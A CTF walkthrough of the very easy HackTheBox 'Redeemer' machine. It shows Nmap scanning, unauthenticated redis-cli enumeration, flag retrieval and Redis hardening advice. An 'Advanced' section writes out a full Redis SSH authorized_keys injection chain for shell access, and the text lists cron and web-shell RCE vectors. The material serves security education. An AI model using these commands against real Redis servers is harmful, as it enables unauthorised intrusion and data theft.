# Redeemer - HackTheBox CTF Walkthrough

## Machine Information
- **Machine Name:** Redeemer
- **IP Address:** 10.129.157.97
- **Difficulty:** Very Easy
- **Operating System:** Linux (Ubuntu 5.4.0-77-generic x86_64)

## Table of Contents
1. [Reconnaissance](#reconnaissance)
2. [Enumeration](#enumeration)
3. [Exploitation](#exploitation)
4. [Flag Capture](#flag-capture)
5. [Key Takeaways](#key-takeaways)

---

## Reconnaissance

### Initial Nmap Scan

I performed an Nmap scan to identify open ports and running services on the target machine.

**Command:**
```bash
nmap -sV -sC -p 21,22,80,443,445,3389,6379,3306,5432 10.129.157.97
```

**Flags Explained:**
- `-sV`: Version detection - probes open ports to determine service/version info
- `-sC`: Default scripts - runs a collection of default NSE scripts for enumeration
- `-p`: Specifies ports to scan (common service ports including Redis default port 6379)

**Results:**
```
PORT     STATE  SERVICE       VERSION
21/tcp   closed ftp
22/tcp   closed ssh
80/tcp   closed http
443/tcp  closed https
445/tcp  closed microsoft-ds
3306/tcp closed mysql
3389/tcp closed ms-wbt-server
5432/tcp closed postgresql
6379/tcp open   redis         Redis key-value store 5.0.7
```

### Key Findings

1. **Redis Service (Port 6379)**: Running Redis 5.0.7
2. **Single Open Port**: Only port 6379 is accessible
3. **All Other Services**: SSH, HTTP, FTP, MySQL, PostgreSQL are closed
4. **Attack Surface**: Limited to Redis exploitation

---

## Enumeration

### What is Redis?

**Redis (Remote Dictionary Server)** is an open-source, in-memory data structure store used as:
- Database
- Cache
- Message broker
- Session storage

**Key Characteristics:**
- Stores data in key-value pairs
- Extremely fast (in-memory storage)
- Supports various data structures (strings, hashes, lists, sets, sorted sets)
- Often used for caching, session management, and real-time applications

### Redis Service Analysis

**Command to get server information:**
```bash
redis-cli -h 10.129.157.97 INFO
```

**Critical Information Discovered:**

```
# Server
redis_version:5.0.7
redis_mode:standalone
os:Linux 5.4.0-77-generic x86_64
tcp_port:6379
config_file:/etc/redis/redis.conf

# Keyspace
db0:keys=4,expires=0,avg_ttl=0
```

**Vulnerability Identified:** Unauthenticated Redis Access

The Redis server is accessible without any authentication (no password required). This is a critical security misconfiguration that allows anyone to:
- Read all stored data
- Modify or delete data
- Execute commands
- Potentially gain remote code execution

**Database Analysis:**
- **Database 0 (db0)**: Contains 4 keys
- **No expiration**: Keys do not have TTL (Time To Live) set
- **No authentication**: `requirepass` directive is not configured

### Connecting to Redis

Since Redis is accessible without authentication, we can connect directly using the `redis-cli` tool.

**Command:**
```bash
redis-cli -h 10.129.157.97
```

**Alternative (for scripting):**
```bash
redis-cli -h 10.129.157.97 <command>
```

---

## Exploitation

### Step 1: List All Keys

First, I enumerated all keys stored in the Redis database.

**Command:**
```bash
redis-cli -h 10.129.157.97 KEYS "*"
```

**Result:**
```
flag
stor
numb
temp
```

**Keys Found:**
- `flag` - Most likely contains the CTF flag
- `stor` - Unknown data
- `numb` - Unknown data
- `temp` - Unknown data (possibly temporary data)

### Step 2: Retrieve Key Values

**Command to get a specific key:**
```bash
redis-cli -h 10.129.157.97 GET <key_name>
```

**Retrieved Data:**

| Key | Value | Notes |
|-----|-------|-------|
| `flag` | `03e1d2b376c37ab3f5319922053953eb` | **Target flag** |
| `stor` | `e80d635f95686148284526e1980740f8` | Additional data (hash) |
| `numb` | `bb2c8a7506ee45cc981eb88bb81dddab` | Additional data (hash) |
| `temp` | `1c98492cd337252698d0c5f631dfb7ae` | Temporary data (hash) |

### Redis Commands Used

| Command | Purpose | Example |
|---------|---------|---------|
| `INFO` | Display server information | `redis-cli -h 10.129.157.97 INFO` |
| `KEYS *` | List all keys in current database | `redis-cli -h 10.129.157.97 KEYS "*"` |
| `GET <key>` | Retrieve value of a key | `redis-cli -h 10.129.157.97 GET flag` |
| `SELECT <db>` | Switch to different database | `redis-cli -h 10.129.157.97 SELECT 0` |
| `DBSIZE` | Get number of keys in current db | `redis-cli -h 10.129.157.97 DBSIZE` |

---

## Flag Capture

### Retrieving the Flag

**Command:**
```bash
redis-cli -h 10.129.157.97 GET flag
```

**Flag:** `03e1d2b376c37ab3f5319922053953eb`

✅ **Root flag successfully captured!**

---

## Key Takeaways

### Vulnerabilities Exploited

1. **Unauthenticated Redis Access**: The primary vulnerability was the Redis server accepting connections without authentication
2. **No Network Segmentation**: Redis was exposed to external networks without firewall protection
3. **Sensitive Data Exposure**: Critical data (flags, hashes) stored in an unsecured database

### Why is Unauthenticated Redis Dangerous?

An open Redis instance can lead to:

1. **Data Breach**: Attackers can read all stored data (session tokens, user data, cache)
2. **Data Manipulation**: Modify or delete critical application data
3. **Remote Code Execution**: Write SSH keys, cron jobs, or web shells
4. **Denial of Service**: Delete all keys or flood the server
5. **Lateral Movement**: Use stored credentials to access other systems

### Real-World Impact

This vulnerability has been exploited in numerous real-world attacks:
- **Ransomware attacks** targeting exposed Redis instances
- **Cryptocurrency mining** malware deployment
- **Data exfiltration** from cloud environments
- **Session hijacking** in web applications

---

## Security Lessons

### For System Administrators

1. **Enable Authentication**:
   ```bash
   # In redis.conf
   requirepass your_strong_password_here
   ```

2. **Bind to Localhost Only** (if external access not needed):
   ```bash
   # In redis.conf
   bind 127.0.0.1 ::1
   ```

3. **Use Firewall Rules**:
   ```bash
   # Allow only specific IPs
   iptables -A INPUT -p tcp --dport 6379 -s TRUSTED_IP -j ACCEPT
   iptables -A INPUT -p tcp --dport 6379 -j DROP
   ```

4. **Disable Dangerous Commands**:
   ```bash
   # In redis.conf
   rename-command FLUSHDB ""
   rename-command FLUSHALL ""
   rename-command KEYS ""
   rename-command CONFIG ""
   ```

5. **Use TLS/SSL Encryption** (Redis 6.0+):
   ```bash
   # In redis.conf
   tls-port 6379
   port 0
   tls-cert-file /path/to/redis.crt
   tls-key-file /path/to/redis.key
   tls-ca-cert-file /path/to/ca.crt
   ```

6. **Run Redis with Limited Privileges**:
   - Never run as root
   - Use dedicated user account
   - Apply principle of least privilege

7. **Enable Logging and Monitoring**:
   ```bash
   # In redis.conf
   logfile /var/log/redis/redis-server.log
   loglevel notice
   ```

8. **Keep Redis Updated**: Ensure you're running the latest stable version

9. **Implement Network Segmentation**: Place Redis in a private subnet

10. **Regular Security Audits**: Scan for exposed Redis instances using tools like Shodan or internal scanners

### For Penetration Testers

1. **Check Default Ports**: Redis typically runs on port 6379
2. **Test Authentication**: Try connecting without credentials
3. **Enumerate Keys**: Use `KEYS *` to discover stored data (use with caution in production)
4. **Check INFO Output**: Gather version, OS, and configuration details
5. **Test Command Execution**: Verify which commands are allowed
6. **Look for RCE Opportunities**: Check if you can write files, modify configs, or schedule tasks

### Tools Used

| Tool | Purpose | Installation |
|------|---------|--------------|
| Nmap | Port scanning and service detection | Pre-installed on Kali |
| redis-cli | Redis command-line client | `apt install redis-tools` |

---

## Attack Chain Summary

```
1. Nmap Scan
   └─> Discovered Redis on port 6379

2. Service Enumeration
   └─> Identified Redis 5.0.7 (no authentication)

3. Connection Attempt
   └─> Successfully connected without credentials

4. Key Enumeration
   └─> Found 4 keys: flag, stor, numb, temp

5. Data Exfiltration
   └─> Retrieved flag value

6. Mission Complete
   └─> Flag captured: 03e1d2b376c37ab3f5319922053953eb
```

---

## Additional Redis Security Considerations

### Common Redis Attack Vectors

1. **Unauthorized Access**:
   - No password configured
   - Weak passwords
   - Exposed to internet

2. **Remote Code Execution**:
   - Writing SSH authorized_keys
   - Modifying cron jobs
   - Creating web shells
   - Module loading (if enabled)

3. **Data Exfiltration**:
   - Dumping all keys and values
   - Stealing session tokens
   - Accessing cached sensitive data

4. **Denial of Service**:
   - `FLUSHALL` - Delete all data
   - `FLUSHDB` - Delete current database
   - Resource exhaustion attacks

### Example: SSH Key Injection (Advanced)

If we had write access, we could potentially gain shell access:

```bash
# Generate SSH key pair
ssh-keygen -t rsa -f redis_key

# Set Redis directory to SSH directory
redis-cli -h TARGET_IP CONFIG SET dir /home/user/.ssh/

# Set database filename
redis-cli -h TARGET_IP CONFIG SET dbfilename authorized_keys

# Write SSH key
cat redis_key.pub | redis-cli -h TARGET_IP -x SET key

# Save to disk
redis-cli -h TARGET_IP SAVE

# Connect via SSH
ssh -i redis_key user@TARGET_IP
```

**Note**: This attack requires:
- Write permissions to the target directory
- Knowledge of valid username
- Redis running with sufficient privileges

---

## Redis Best Practices Summary

### Security Checklist

- [ ] Enable `requirepass` authentication
- [ ] Bind to localhost or specific IPs only
- [ ] Implement firewall rules
- [ ] Disable dangerous commands
- [ ] Run as non-privileged user
- [ ] Enable TLS/SSL encryption
- [ ] Keep Redis updated
- [ ] Monitor logs for suspicious activity
- [ ] Regular security audits
- [ ] Use strong passwords (if authentication enabled)
- [ ] Implement rate limiting
- [ ] Configure maxmemory and eviction policies
- [ ] Use Redis ACLs (Redis 6.0+) for fine-grained access control

### Monitoring Commands

```bash
# Check connected clients
redis-cli -h TARGET_IP CLIENT LIST

# Monitor real-time commands
redis-cli -h TARGET_IP MONITOR

# Check slow log
redis-cli -h TARGET_IP SLOWLOG GET 10

# Get memory stats
redis-cli -h TARGET_IP MEMORY STATS
```

---

## Comparison: Fawn vs Redeemer

| Aspect | Fawn | Redeemer |
|--------|------|----------|
| **Service** | FTP (vsftpd) | Redis |
| **Port** | 21 | 6379 |
| **Vulnerability** | Anonymous FTP | No authentication |
| **Data Access** | File system | Key-value store |
| **Exploitation** | File download | Database queries |
| **Real-world Risk** | Medium | High |
| **RCE Potential** | Low | High |

Both challenges demonstrate the critical importance of:
- Proper authentication configuration
- Network security controls
- Following security best practices
- Regular security audits

---

## Conclusion

The "Redeemer" machine demonstrates the severe security risks of misconfigured Redis instances. This very easy CTF emphasizes:

- **Default configurations can be dangerous**: Redis defaults to no authentication
- **Network exposure**: Services should not be exposed without proper security controls
- **Defense in depth**: Multiple layers of security (authentication, firewall, encryption)
- **Service-specific knowledge**: Understanding how services work aids in both attack and defense

**Key Statistics:**
- **Time to Compromise:** < 3 minutes
- **Difficulty Rating:** 1/10 (Very Easy)
- **Primary Skill Tested:** Redis enumeration and basic NoSQL database interaction
- **Commands Used:** 4 (INFO, KEYS, GET)
- **Authentication Required:** None (vulnerability)

### Lessons Learned

1. **Never expose databases directly to the internet**
2. **Always enable authentication on network services**
3. **Use principle of least privilege**
4. **Implement network segmentation**
5. **Regular security scanning can prevent exploitation**

This challenge serves as a reminder that even simple misconfigurations can lead to complete compromise of sensitive data. In a real-world scenario, an exposed Redis instance could contain:
- User session data
- Cached credentials
- API tokens
- Application state
- Sensitive business data

---

**Date Completed:** October 22, 2025  
**Author:** Jack  
**Platform:** HackTheBox  
**Difficulty:** Very Easy  
**Category:** Enumeration, NoSQL Databases, Security Misconfigurations
